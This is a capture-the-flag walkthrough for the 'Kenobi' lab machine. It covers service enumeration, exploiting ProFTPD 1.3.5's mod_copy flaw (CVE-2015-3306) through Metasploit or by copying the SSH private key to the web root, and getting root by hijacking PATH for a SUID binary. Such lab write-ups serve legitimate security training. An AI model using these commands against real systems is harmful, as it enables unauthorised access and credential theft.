# Kenobi — Walkthrough

**Difficulty:** Easy | **Category:** Linux Exploitation (Samba & ProFTPD)

## Recon
```bash
nmap -sV -sC -p- <TARGET_IP>
```
Expected: 21 (ProFTPD), 22 (SSH), 139/445 (Samba), 111/2049 (NFS/rpcbind).

## SMB Enumeration
```bash
smbclient -L //<TARGET_IP>/ -N
smbmap -H <TARGET_IP>
```
An anonymous share exposes a binary confirming the FTP service version.

## FTP Version Identification
```bash
nc -nv <TARGET_IP> 21
```
Banner returns ProFTPD 1.3.5 — vulnerable to CVE-2015-3306 (`mod_copy`).

## Exploitation
```bash
searchsploit proftpd 1.3.5
```
Via Metasploit:
```
msfconsole
use exploit/unix/ftp/proftpd_modcopy_exec
set RHOSTS <TARGET_IP>
set SITEPATH /var/www/html
run
```
Or manually copy the target's `id_rsa` to a web-readable location using the `mod_copy` SITE CPFR/CPTO commands, then:
```bash
curl http://<TARGET_IP>/id_rsa
chmod 600 id_rsa
ssh -i id_rsa kenobi@<TARGET_IP>
```

## Privilege Escalation
```bash
find / -perm -4000 2>/dev/null
```
A custom SUID binary (`/usr/bin/menu`) invokes commands without an absolute path.
```bash
echo -e '#!/bin/bash\n/bin/bash -p' > /tmp/curl
chmod +x /tmp/curl
export PATH=/tmp:$PATH
/usr/bin/menu
```
Select the option invoking the hijacked binary — spawns a root shell.
